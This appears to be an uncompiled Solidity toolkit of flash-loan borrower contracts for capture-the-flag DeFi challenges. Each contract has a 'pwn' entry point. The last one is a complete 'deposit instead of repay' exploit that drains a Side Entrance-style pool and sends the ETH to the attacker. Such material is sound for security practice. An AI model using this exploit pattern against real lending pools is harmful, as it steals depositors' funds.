// SPDX-License-Identifier: MIT
// Flash-loan receivers: ERC-3156, Uniswap v2 flash swap, Aave v3, Balancer v2, and the 'deposit instead of repay' trick.
// NOT compiled on the machine that wrote it (no solc there): run `forge build` once before a CTF.
pragma solidity ^0.8.20;

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

// ------------------------------------------------------------------ ERC-3156
interface IERC3156Lender {
    function flashLoan(address receiver, address token, uint256 amount, bytes calldata data) external returns (bool);
}

contract Erc3156Borrower {
    address public immutable owner = msg.sender;

    function pwn(address lender, address token, uint256 amount) external {
        IERC3156Lender(lender).flashLoan(address(this), token, amount, "");
        IERC20(token).transfer(owner, IERC20(token).balanceOf(address(this)));
    }

    function onFlashLoan(address, address token, uint256 amount, uint256 fee, bytes calldata) external returns (bytes32) {
        // ... use the money: swap to move a price, deposit to take a snapshot, vote, ...
        IERC20(token).approve(msg.sender, amount + fee);
        return keccak256("ERC3156FlashBorrower.onFlashLoan");
    }
}

// ------------------------------------------------------------------ Uniswap v2 flash swap
interface IPair {
    function token0() external view returns (address);
    function token1() external view returns (address);
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

contract UniV2FlashSwap {
    address public immutable owner = msg.sender;

    // borrow `amount` of token0 (borrowToken0 = true) or token1
    function pwn(address pair, uint256 amount, bool borrowToken0) external {
        IPair(pair).swap(borrowToken0 ? amount : 0, borrowToken0 ? 0 : amount, address(this), abi.encode(borrowToken0));
    }

    function uniswapV2Call(address, uint256 amount0, uint256 amount1, bytes calldata data) external {
        bool borrowToken0 = abi.decode(data, (bool));
        address token = borrowToken0 ? IPair(msg.sender).token0() : IPair(msg.sender).token1();
        uint256 amount = borrowToken0 ? amount0 : amount1;
        // ... use the money ...
        uint256 repay = amount * 1000 / 997 + 1;                       // 0.3 % fee, rounded up
        IERC20(token).transfer(msg.sender, repay);
        IERC20(token).transfer(owner, IERC20(token).balanceOf(address(this)));
    }
}

// ------------------------------------------------------------------ Aave v3
interface IAavePool {
    function flashLoanSimple(address receiver, address asset, uint256 amount, bytes calldata params, uint16 referral) external;
}

contract AaveBorrower {
    function pwn(address pool, address asset, uint256 amount) external {
        IAavePool(pool).flashLoanSimple(address(this), asset, amount, "", 0);
    }

    function executeOperation(address asset, uint256 amount, uint256 premium, address, bytes calldata) external returns (bool) {
        // ... use the money ...
        IERC20(asset).approve(msg.sender, amount + premium);
        return true;
    }
}

// ------------------------------------------------------------------ Balancer v2
interface IBalancerVault {
    function flashLoan(address recipient, address[] calldata tokens, uint256[] calldata amounts, bytes calldata userData) external;
}

contract BalancerBorrower {
    function pwn(address vault, address token, uint256 amount) external {
        address[] memory t = new address[](1);
        uint256[] memory a = new uint256[](1);
        t[0] = token;
        a[0] = amount;
        IBalancerVault(vault).flashLoan(address(this), t, a, "");
    }

    function receiveFlashLoan(address[] calldata tokens, uint256[] calldata amounts, uint256[] calldata fees, bytes calldata) external {
        // ... use the money ...
        IERC20(tokens[0]).transfer(msg.sender, amounts[0] + fees[0]);
    }
}

// ------------------------------------------------------------------ "repay" by depositing (DVDF Side entrance)
interface ISideEntrancePool {
    function flashLoan(uint256 amount) external;
    function deposit() external payable;
    function withdraw() external;
}

contract DepositInsteadOfRepay {
    ISideEntrancePool public immutable pool;
    address public immutable owner = msg.sender;

    constructor(address p) {
        pool = ISideEntrancePool(p);
    }

    function pwn() external {
        pool.flashLoan(address(pool).balance);
        pool.withdraw();
        (bool ok,) = owner.call{value: address(this).balance}("");
        require(ok, "payout failed");
    }

    function execute() external payable {           // the pool's callback name
        pool.deposit{value: msg.value}();
    }

    receive() external payable {}
}
